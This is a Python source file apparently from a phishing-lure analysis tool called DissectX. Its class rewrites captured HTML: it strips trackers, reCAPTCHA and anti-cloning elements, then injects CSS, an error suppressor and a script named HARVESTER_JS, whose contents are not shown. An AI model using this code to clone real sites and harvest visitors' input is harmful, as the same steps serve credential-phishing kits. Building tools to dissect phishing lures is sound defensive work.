import re
import logging
from typing import Dict, Any, Optional
from src.infrastructure.web.constants import TRACKERS_REGEX, CSS_INJECTION, ERROR_SUPPRESSOR, HARVESTER_JS

class LureInstrumenter:
    """Domain Service for surgical instrumentation of phishing lures."""
    
    def __init__(self):
        pass

    def instrument(self, html: str) -> str:
        """
        Applies standard DissectX instrumentation patches to a lure.
        
        Args:
            html: Raw HTML content.
            
        Returns:
            Instrumented HTML.
        """
        logging.debug("[*] LureInstrumenter: Applying standard patches...")
        
        # 1. Strip Tracking & Anti-Cloning
        html = re.sub(r'<script[^>]*src=[^>]*?' + TRACKERS_REGEX + r'[^>]*?></script>', '<!-- Stripped Tracker Script -->', html, flags=re.I)
        html = re.sub(r'<script[^>]*>[\s\S]*?recaptcha\.anchor\.ErrorMain\.init[\s\S]*?</script>', '<!-- Stripped Inline Captcha -->', html, flags=re.I)
        html = re.sub(r'<div[^>]*id="rc-anchor-container"[\s\S]*?</div>', '<!-- Stripped Anchor Container -->', html, flags=re.I)
        html = re.sub(r'navigator\.serviceWorker\.register', '// SW Disabled', html)

        # 2. Inject CSS/JS Headers
        if "<head>" in html:
            html = html.replace("<head>", "<head>" + CSS_INJECTION + ERROR_SUPPRESSOR)
        else:
            html = CSS_INJECTION + ERROR_SUPPRESSOR + html

        # 3. Inject Harvester JS
        if "</body>" in html:
            html = html.replace("</body>", HARVESTER_JS + "</body>")
        else:
            html = html + HARVESTER_JS
            
        return html
